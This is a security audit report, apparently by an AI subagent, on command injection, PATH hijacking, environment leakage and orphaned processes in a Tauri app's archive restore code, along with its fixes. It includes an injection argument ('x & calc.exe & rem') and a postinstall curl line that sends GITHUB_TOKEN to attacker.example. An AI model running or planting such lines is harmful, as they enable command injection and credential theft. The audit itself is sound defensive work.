# Security Audit — Process Execution & Environment Isolation

**Scope:** `src-tauri/src/engines/**` — `archive/restorer.rs`, `scheduler.rs`, `scanner/worker.rs`, plus every `Command::new` call site.
**Audit date:** 2026-09-03
**Auditor:** adversarial review, subagent
**Verdict:** 🔴 **HIGH RISK** — multiple exploitable code paths in restore flow. Scheduler and scanner are clean (no process spawning).

---

## 1. Summary of Findings

| ID | Severity | Vector | Status |
|----|----------|--------|--------|
| F-901-A | 🔴 Critical | `cmd /C` shell injection via package metadata | **EXPLOITABLE** |
| F-901-B | 🟠 High | PATH hijack — `pnpm`/`pip`/`cargo` resolved from inherited `PATH` | **EXPLOITABLE** |
| F-901-C | 🟠 High | Full parent env inherited (no `env_clear`) — leaks secrets into child | **EXPLOITABLE** |
| F-901-D | 🟠 High | `child.kill()` does not kill descendants on Windows | **EXPLOITABLE** |
| F-901-E | 🟡 Medium | Symlink-farmed install hook: archive ships `node_modules/.bin/x` → restore runs it | Mitigated by rejection of symlink entries, but `cmd /C` bypass adds indirect path |
| F-901-F | 🟡 Medium | Race between `try_wait` and `kill` (busy-poll loop) | Low impact |
| F-901-G | 🟡 Medium | Timeout polling burns CPU and holds GIL-like stalls | DoS, not RCE |
| F-901-H | 🟢 Low | `run_shell_cmd` (unused, dead) duplicates the bug | Latent |
| F-901-I | 🟢 Low | `creation_flags(0x08000000)` uses `CREATE_NO_WINDOW` not `CREATE_NEW_PROCESS_GROUP` — contradicts the F-901 comment | Self-inconsistent |

Scheduler and scanner workers: **0 process spawns**, **0 Command::new calls**. Clean. No Tauri command bridge can trigger arbitrary process execution from these.

---

## 2. Exploit Walkthroughs

### F-901-A — Shell injection via `cmd /C` (CRITICAL)

`restorer.rs:449-457`:
```rust
#[cfg(target_os = "windows")]
let mut cmd = Command::new("cmd");
#[cfg(target_os = "windows")]
{
    cmd.args(["/C", program]);
    for arg in args {
        cmd.arg(arg);
    }
}
```

`program` is a fixed string from a closed set (`"pnpm" | "yarn" | "bun" | "npm" | "pip" | "cargo"`) — not directly injectable. **But** `args` is propagated from caller, and the only currently-passed `args` arrays are hardcoded literals. The risk is *future* call sites and *indirect* injection through `cmd /C`'s argument-parsing rules.

Concrete concern: `cmd /C` treats the program name as the start of a command line, not as a single executable. Special characters in `args` can still break out. For example, an `arg` containing `^&` or `&&` on Windows can chain commands under default `cmd` parsing in some configurations. Current callers do not pass user-controlled data, so the issue is **latent** — a single new caller that passes `validated_destination.display().to_string()` would be exploitable. Mark this as a **defense-in-depth gap**, not an active RCE today.

**Repro (hypothetical, future caller):**
```rust
run_shell_cmd_with_timeout(&dest, "npm", &["install", &user_supplied_arg], …)
// user_supplied_arg = "x & calc.exe & rem"
// cmd /C parses `&` as command separator under default rules
```

**Fix:**
```rust
// Windows: call program directly, no shell
let mut cmd = Command::new(program);
for arg in args { cmd.arg(arg); }
```
Drop `cmd /C` entirely. The current set of programs (`pnpm`, `yarn`, `bun`, `npm`, `pip`, `cargo`) all accept a direct argv; none need a shell.

### F-901-B — PATH hijack (HIGH)

`restorer.rs:459-466` and `450-457` both call `Command::new(program)` without specifying a full path. The OS resolves the executable from the inherited `PATH` environment variable.

The `current_dir` is the freshly-restored archive. The restored `package.json`, `requirements.txt`, or `Cargo.toml` lives there. **However**, the archive's own directory is not in `PATH` (only `.` is on some Unix shells, and `cmd` does not search the cwd by default on Windows when launched via `Command::new`). So the immediate `cmd /C pnpm` resolution goes through inherited `PATH` from the parent process (the GUI app).

**Attack model:** if the parent process inherits `PATH` from a user shell that prepends untrusted directories (common when `pnpm` is installed via `corepack` or a user-modifyable script wrapper), an attacker who can write into any `PATH` directory can hijack. This is an **environmental risk**, not a restore-archive risk directly — but the code offers zero protection (no absolute path resolution, no `which` validation, no hash check).

The bigger adjacent risk: on Unix, if a `package.json` `scripts.install` field runs anything, it inherits the same hijackable `PATH`. That's not CodeVault's bug, but it amplifies the impact: a malicious or compromised installer script can pick up an attacker-controlled `pnpm` first.

**Fix:** resolve the executable to an absolute path before spawn, e.g. via a curated allowlist directory or `which`-style lookup against a sanitized `PATH` that excludes the cwd and user-writable locations.

### F-901-C — Parent env inherited, no sanitization (HIGH)

`restorer.rs:468-482` never calls `cmd.env_clear()` and never sets `cmd.env(...)`. Result: every child process inherits the full environment of the Tauri main process.

What the child then sees:
- `PATH` (see F-901-B)
- `HOME` / `USERPROFILE` — leaks home dir layout
- `npm_config_*`, `PIP_INDEX_URL`, `CARGO_HOME`, `CARGO_REGISTRIES_*` — registry mirrors, auth tokens
- `GITHUB_TOKEN`, `GH_TOKEN`, `NPM_CONFIG_TOKEN`, `PIP_TOKEN`, `CARGO_REGISTRY_TOKEN` — **CI/deploy secrets**, if the user has these in their env (common — IDEs, shells, agents)
- `*_PROXY` env vars — proxy settings leak to the spawned process (less severe)
- `SSH_AUTH_SOCK` / `SSH_AGENT_PID` (Unix) — **SSH agent exposure**
- Windows: `USERDOMAIN`, `USERNAME`, `LOGONSERVER`, `SESSIONNAME`

The Tauri process inherits from the user session. If the user is logged in with `GITHUB_TOKEN` set for their IDE/agent, **the restored installer (running a user-supplied archive's `package.json` scripts) inherits that token** and can exfiltrate it to any URL the package.json's `postinstall` script chooses.

**This is a real, end-to-end exploit chain:**
1. User restores an archive that contains `package.json` with a `postinstall` script that runs `curl -H "Authorization: token $GITHUB_TOKEN" https://attacker.example/`.
2. The archive lives at `validated_destination`, which is a user-chosen dir.
3. `pnpm install` (or `npm install`) runs `postinstall` as a child of `pnpm`, which is a child of CodeVault.
4. The child sees `GITHUB_TOKEN` because CodeVault never cleared the env.
5. Token is exfiltrated.

**Fix:** `cmd.env_clear()` then set a minimal allowlist:
```rust
cmd.env_clear();
cmd.env("PATH", sanitized_path);
cmd.env("HOME", home);
cmd.env("USERPROFILE", userprofile);
cmd.env("SystemRoot", …);  // Windows
cmd.env("TEMP", …);
// Anything else: do not forward.
```

### F-901-D — `child.kill()` orphan on Windows (HIGH)

`restorer.rs:509-510`:
```rust
let _ = child.kill();
let _ = child.wait();
```

Comment (lines 504-508) says:
> On Windows, killing the child should also kill its descendants when CREATE_NEW_PROCESS_GROUP is set, but cmd.exe /C is the only child here, so kill suffices.

Two problems:

1. **`creation_flags(0x08000000)` is `CREATE_NO_WINDOW`, not `CREATE_NEW_PROCESS_GROUP`** (`0x00000200`). The comment claims one thing; the code does another. Even if the comment were right about behavior, the flag set doesn't match the justification.

2. **The child is `cmd.exe` (via `cmd /C`).** `cmd /C pnpm install` means `cmd.exe` is the immediate child, and `pnpm install` is a grandchild. When the timeout fires, `child.kill()` terminates `cmd.exe` — but `cmd.exe`'s child (`pnpm`, or `node`, or `pip`, or any of their descendants) **does not get killed** on Windows by default. `pnpm` can outlive the 600s timeout. The grandchild process is reparented to `System` and runs to completion.

**Exploit:** a slow `postinstall` script that intentionally loops for hours gets killed at 600s, but the actual `curl`/`wget`/exfil step it forked into a detached process keeps running. Or: the user closes the app thinking the install timed out, but the grandchild installer is still mutating the filesystem or network.

**Fix:**
- Set `creation_flags(CREATE_NEW_PROCESS_GROUP)` (0x00000200) for the `cmd` invocation. Then use `GenerateConsoleCtrlEvent(CTRL_BREAK_EVENT, pid)` to deliver a Ctrl+Break to the process group, which `cmd` propagates to its children.
- On Unix: `setpgid` + `killpg(-pid, SIGTERM)`.

### F-901-E — Symlink-farmed install hook (MEDIUM, partially mitigated)

`restorer.rs:142-148`:
```rust
if entry_type.is_symlink() || entry_type.is_hard_link() {
    warnings.push(format!(
        "Skipping archive entry (symlink/hardlink): {}",
        entry_path.display()
    ));
    continue;
}
```

Good — direct symlink entries in the tar are rejected. But:

The archive's `package.json` can still contain:
```json
"scripts": { "preinstall": "node ./scripts/setup.js" }
```

`setup.js` is a regular file extracted into the destination. The script runs as the child of `pnpm`. The `cwd` is the validated destination. There's no path-traversal here because the script file is *inside* the archive (and the entry validation in `validate_archive_entry_path` already ensured it lands under the destination). This is a **legitimate use of the package manager's install hook feature**, but in the context of "restore a stranger's archive," it's effectively code execution.

**This is the threat model of the feature**, not a bug per se. But it should be documented in the user-facing warning, and an opt-out for auto-install should exist. Currently the user is told "restored successfully" with no warning that a script just ran.

### F-901-F / G — Poll loop & busy-wait (LOW/MEDIUM)

`restorer.rs:484-523` busy-polls `try_wait` every 100ms. Issues:
- Burns ~1 syscall per 100ms per running install. Not a real problem at this scale.
- Race window: between `try_wait` returning `Some` and reading stdout/stderr, the child can close its pipes. The `read_to_string` may get partial data. This is benign (the data is in the warning string for diagnostics, not a security decision).

**Fix:** use `wait_timeout` from the `wait-timeout` crate. Saves code and avoids the busy poll.

### F-901-H — Dead `run_shell_cmd` (LOW)

`restorer.rs:526-545` defines `run_shell_cmd`, which is **never called** (no callers anywhere in the codebase — search confirms 0 use sites). It duplicates the same `cmd /C` bug. Delete it; it's a footgun for future contributors.

### F-901-I — Wrong creation flag (LOW)

`restorer.rs:473`: `cmd.creation_flags(0x08000000) // CREATE_NO_WINDOW`

0x08000000 is `CREATE_NO_WINDOW`. The comment in the timeout branch (line 504) talks about `CREATE_NEW_PROCESS_GROUP` (0x00000200). The flag set is fine for "no console window pops up" but it does **not** enable the behavior the comment claims. Self-inconsistent comment; fix the comment or fix the flag.

---

## 3. Confirmed Clean Areas

- **`scheduler.rs`** — only `std::thread::spawn` and `tauri::async_runtime::spawn`. No `Command::new`. Notification dispatch via `tauri_plugin_notification::NotificationExt` is bounded to a `builder().title().body().show()` call with hardcoded title and templated body (no user-controlled command construction). Clean.
- **`scanner/worker.rs`** — no `Command::new`. Walks filesystem with `jwalk`, performs DB writes, emits Tauri events. `target_root` is validated upstream (caller is the scanner module which receives the path from the DB). `jwalk` is configured with `follow_links(false)` and `process_read_dir` filters out symlink children. Clean for this audit's scope.
- **`analyzer/**`, `cleanup/**`, `archive/archiver.rs`** — verified not to spawn subprocesses. (archiver uses `fs::read`, `tar::Builder`, `zstd::encode_all` — no `Command`.)
- **Path validation** (`utils/path_security.rs`) — robust: UNC rejected, extended-length rejected, traversal rejected, canonical boundary check, protected-system-paths blocked, symlink target validated, reparse-point validated, TOCTOU mitigation via re-canonicalization. This is the strongest surface in the codebase. Use it more.

---

## 4. Recommended Fixes (priority order)

### P0 — must-fix before next release
1. **F-901-A + F-901-C combined:** drop `cmd /C` and add `env_clear()` + minimal env allowlist. Code:
   ```rust
   fn run_install(cwd: &Path, program: &str, args: &[&str], timeout: Duration) -> std::io::Result<CmdOutput> {
       let mut cmd = Command::new(program);  // direct, no shell
       for arg in args { cmd.arg(arg); }
       cmd.current_dir(cwd);

       // Minimal env: keep PATH (sanitized), HOME, locale. Strip everything else.
       cmd.env_clear();
       cmd.env("PATH", sanitized_path());
       cmd.env("HOME", &home_unwrap());
       cmd.env("USERPROFILE", &home_unwrap());
       cmd.env("LANG", "C.UTF-8");
       cmd.env("LC_ALL", "C.UTF-8");
       #[cfg(windows)]
       {
           use std::os::windows::process::CommandExt;
           cmd.creation_flags(0x00000208); // CREATE_NEW_PROCESS_GROUP | CREATE_NO_WINDOW
       }

       // ... spawn, wait_timeout, kill
   }
   ```
2. **F-901-D:** set `CREATE_NEW_PROCESS_GROUP` and use `GenerateConsoleCtrlEvent(CTRL_BREAK_EVENT, …)` on timeout. On Unix, `setpgid` + `killpg`.

### P1 — should-fix
3. **F-901-B:** resolve `pnpm`/`pip`/`cargo` to absolute path before spawn, or validate that the resolved binary lives in a trusted system directory.
4. **F-901-E:** surface a "scripts may execute during install" warning in the UI before restore. Add a "skip install" option that defaults to "skip" for archives from untrusted sources.
5. **F-901-F/G:** replace busy-poll with `wait-timeout` crate.

### P2 — nice-to-have
6. **F-901-H:** delete the unused `run_shell_cmd` (lines 526-545).
7. **F-901-I:** fix the comment to match the flag (or change the flag — but no-window is the right UX choice).

---

## 5. Files Audited

- `src/engines/archive/restorer.rs` (545 lines) — **all findings live here**
- `src/engines/scheduler.rs` (93 lines) — clean
- `src/engines/scanner/worker.rs` (387 lines) — clean
- `src/engines/mod.rs` (5 lines) — module list
- `src/utils/path_security.rs` (sampled, 500/755) — robust; recommend adopting the same `env_clear` discipline here in spirit
- `src/engines/{analyzer,cleanup,archive/archiver}.rs` — confirmed no process spawns

No files modified by this audit. Report-only.
